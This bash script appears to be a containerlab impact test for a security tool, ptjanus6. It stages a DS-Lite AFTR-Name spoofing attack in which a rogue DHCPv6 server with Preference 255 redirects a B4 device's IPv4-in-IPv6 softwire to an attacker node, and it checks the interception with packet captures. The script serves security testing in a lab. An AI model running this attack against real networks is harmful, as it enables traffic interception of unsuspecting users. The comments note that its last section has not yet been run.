#!/usr/bin/env bash
# ptjanus6 DS-Lite PROVISIONING-PLANE impact test (RFC 6334 AFTR-Name hijack).
#
# Stands up the provisioning plane and proves the dslite-aftr-name-spoof attack has real
# device impact: a B4 that provisions itself over DHCPv6 (legit_prov.py serves opt 64 = the
# REAL AFTR) builds its ipip6 softwire to the real AFTR and round-trips IPv4 - then the rogue
# server (Preference 255 + forged AFTR name) makes the SAME B4 re-provision and build its
# softwire to the ATTACKER instead, so the B4's encapsulated IPv4 is delivered to the attacker.
# Measured by the B4's kernel tunnel `remote` AND by encapsulated packets captured AT the
# attacker - not asserted by absence.
#
# Usage (after `sudo clab deploy -t dslite.clab.yml`):  sudo bash impact_provision.sh
set -uo pipefail

LAB=ptjanus6-dslite
P="clab-${LAB}"
on()  { local n=$1; shift; docker exec "${P}-${n}" "$@"; }
onsh(){ local n=$1; shift; docker exec "${P}-${n}" sh -c "$*"; }
onbg(){ local n=$1; shift; docker exec -d "${P}-${n}" "$@"; }
PT="python3 -m ptjanus6"

ACCESS=2001:db8:a::/64
REAL_AFTR=2001:db8:a::1        # legit AFTR (aftr node, aftr.real.example)
ATTACKER=2001:db8:a::666       # attacker node (aftr.evil.example)
B4_V6=2001:db8:a::2            # B4 softwire local / outer source
INNER_SRC=192.168.1.100
SERVER_V4=203.0.113.1
CGN_V4=203.0.113.254

PASS=0; FAIL=0
ok(){ echo "  [PASS] $1"; PASS=$((PASS+1)); }
no(){ echo "  [FAIL] $1"; FAIL=$((FAIL+1)); }
cap_start(){ local n=$1 bpf=$2 out=$3 secs=$4
             onsh "$n" "rm -f $out"; onbg "$n" sh -c "timeout $secs tcpdump -ln -i eth1 '$bpf' > $out 2>&1"; }
tun_remote(){ on b4 ip -6 tunnel show dslite0 2>/dev/null | grep -oE 'remote [0-9a-f:]+' | awk '{print $2}'; }

echo "== facts =="
echo "  legit provisioner 2001:db8:a::53 serves opt64=aftr.real.example -> ${REAL_AFTR}"
echo "  rogue server (attacker ${ATTACKER}) forges opt64=aftr.evil.example -> ${ATTACKER}"
echo "  B4 ${B4_V6}  inner-src ${INNER_SRC}  server ${SERVER_V4}"

# --- prep: give the B4 a resolver mapping for both AFTR names, and clear its STATIC tunnel
# (the yml's tun0) so the dynamic, DHCPv6-driven softwire is the only one in play.
onsh b4 "printf '%s\n%s\n' '${REAL_AFTR} aftr.real.example' '${ATTACKER} aftr.evil.example' >> /etc/hosts"
onsh b4 "ip -6 tunnel del tun0 2>/dev/null; ip -6 tunnel del dslite0 2>/dev/null; true"

# ---------------------------------------------------------------- 0. BASELINE (legit only)
echo "== baseline: only the legit provisioner is up =="
onsh aftr "conntrack -F 2>/dev/null"
onbg provisioner python3 /opt/lab/legit_prov.py -i eth1 --aftr-name aftr.real.example --preference 100 --timeout 20
sleep 1
on b4 python3 /opt/lab/b4_provision.py -i eth1 --local "$B4_V6" --dev dslite0 --window 4 2>&1 | sed 's/^/    /'
BASE_REMOTE=$(tun_remote)
echo "  B4 softwire remote after legit provisioning: ${BASE_REMOTE:-<none>}"
if [ "${BASE_REMOTE}" = "${REAL_AFTR}" ]; then
  ok "BASELINE: B4 learned the REAL AFTR name and built its softwire to the real AFTR ${REAL_AFTR}"
else no "BASELINE: B4 softwire remote is '${BASE_REMOTE}', expected real AFTR ${REAL_AFTR}"; fi
# datapath proof: legit B4 -> server round-trips through the real AFTR's decap + CGN NAT44
cap_start server "icmp" /tmp/base.cap 6
sleep 1
BASE_PING=$(on b4 ping -c2 -W3 -I "$INNER_SRC" "$SERVER_V4" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
sleep 1
BASE_SRV=$(onsh server "grep -c '${CGN_V4} > ${SERVER_V4}' /tmp/base.cap 2>/dev/null | head -1")
echo "  B4 ping received=${BASE_PING:-0}/2 ; server saw ${BASE_SRV:-0} echo(es) from CGN ${CGN_V4}"
if [ "${BASE_PING:-0}" -ge 1 ] && [ "${BASE_SRV:-0}" -ge 1 ]; then
  ok "BASELINE datapath: B4's IPv4 round-trips over the real-AFTR softwire (legit service works)"
else no "BASELINE datapath did not round-trip (ping=${BASE_PING:-0}, server=${BASE_SRV:-0})"; fi

# ---------------------------------------------------------------- 1. ATTACK (rogue AFTR name)
echo "== attack: dslite-aftr-name-spoof (Preference 255 + forged aftr.evil.example) =="
on b4 sh -c "ip -6 tunnel del dslite0 2>/dev/null; true"
# legit server still answering (pref 100); start the rogue server (pref 255) alongside it.
onbg provisioner python3 /opt/lab/legit_prov.py -i eth1 --aftr-name aftr.real.example --preference 100 --timeout 20
onbg attacker $PT dslite aftr-name-spoof --attack --i-am-authorized --target "$ACCESS" -i eth1 \
     --aftr-name aftr.evil.example -c 0 --timeout 20
sleep 1
on b4 python3 /opt/lab/b4_provision.py -i eth1 --local "$B4_V6" --dev dslite0 --window 5 2>&1 | sed 's/^/    /'
ATK_REMOTE=$(tun_remote)
echo "  B4 softwire remote after the rogue Advertise won: ${ATK_REMOTE:-<none>}"
if [ "${ATK_REMOTE}" = "${ATTACKER}" ]; then
  ok "ATTACK: Preference-255 rogue AFTR name won selection; B4 rebuilt its softwire to the ATTACKER ${ATTACKER}"
else no "ATTACK: B4 softwire remote is '${ATK_REMOTE}', expected attacker ${ATTACKER}"; fi
# datapath proof: the B4's encapsulated IPv4 is now delivered to the ATTACKER (ip6 proto 4).
cap_start attacker "ip6 proto 4 and src ${B4_V6}" /tmp/atk.cap 7
sleep 1
on b4 ping -c2 -W2 -I "$INNER_SRC" "$SERVER_V4" >/dev/null 2>&1
sleep 2
ATK_ENCAP=$(onsh attacker "grep -c '${B4_V6} > ${ATTACKER}' /tmp/atk.cap 2>/dev/null | head -1")
echo "  encapsulated (IPv4-in-IPv6) packets the B4 sent to the ATTACKER: ${ATK_ENCAP:-0}"
onsh attacker "grep '${B4_V6} > ${ATTACKER}' /tmp/atk.cap 2>/dev/null | head -1 | sed 's/^/    atk: /'"
if [ "${ATK_ENCAP:-0}" -ge 1 ]; then
  ok "ATTACK datapath: the B4's IPv4 is now encapsulated to the attacker's AFTR (full softwire MITM, survey 5)"
else no "no encapsulated B4 traffic captured at the attacker"; fi

# ---------------------------------------------------------------- 2. SELF-VERIFY (tool's own P0 loop)
# Re-run the SAME attack with ptjanus6's own impact loop (--verify-window) and report writer, so
# the TOOL ITSELF captures the re-homed softwire (ip6 proto 4) and emits the
# 'dslite-softwire-hijack' finding + a Markdown report - the P0 evidence loop end-to-end, not
# asserted by a side tcpdump.  NOTE: this section was written but has NOT yet been run in a
# containerlab; validate it on a Docker-capable host before relying on it.
echo "== self-verify: ptjanus6's own impact loop emits the finding + report =="
onsh attacker "rm -rf /tmp/ptself; mkdir -p /tmp/ptself"
on b4 sh -c "ip -6 tunnel del dslite0 2>/dev/null; true"
onbg provisioner python3 /opt/lab/legit_prov.py -i eth1 --aftr-name aftr.real.example --preference 100 --timeout 25
# the attack runs WITH its P0 verify observer + Markdown report writer (-o dir)
onbg attacker $PT dslite aftr-name-spoof --attack --i-am-authorized --target "$ACCESS" -i eth1 \
     --aftr-name aftr.evil.example --timeout 15 --verify-window 8 --report md -o /tmp/ptself
sleep 1
on b4 python3 /opt/lab/b4_provision.py -i eth1 --local "$B4_V6" --dev dslite0 --window 5 2>&1 | sed 's/^/    /'
# drive the datapath so the tool's verify observer captures encapsulated IPv4-in-IPv6 here
for _ in 1 2 3; do on b4 ping -c2 -W2 -I "$INNER_SRC" "$SERVER_V4" >/dev/null 2>&1; sleep 1; done
# let the tool's reactive window (15s) + verify window (8s) elapse and the report land
sleep 16
REPORT=/tmp/ptself/dslite-aftr-name-spoof-report.md
PRESENT=$(onsh attacker "test -f ${REPORT} && echo present || echo MISSING")
TOOL_HIT=$(onsh attacker "grep -c 're-homed its DS-Lite softwire' ${REPORT} 2>/dev/null | head -1")
echo "  tool report ${REPORT}: ${PRESENT}"
onsh attacker "grep -m1 -E '#### B4 re-homed|observable' ${REPORT} 2>/dev/null | sed 's/^/    tool: /'"
if [ "${TOOL_HIT:-0}" -ge 1 ]; then
  ok "SELF-VERIFY: ptjanus6's own P0 loop captured the softwire and wrote the dslite-softwire-hijack finding + report"
else no "SELF-VERIFY: tool did not emit the finding/report at ${REPORT}"; fi

echo ""
echo "============ DS-LITE PROVISIONING IMPACT: ${PASS} passed, ${FAIL} failed ============"
exit $(( FAIL > 0 ? 1 : 0 ))
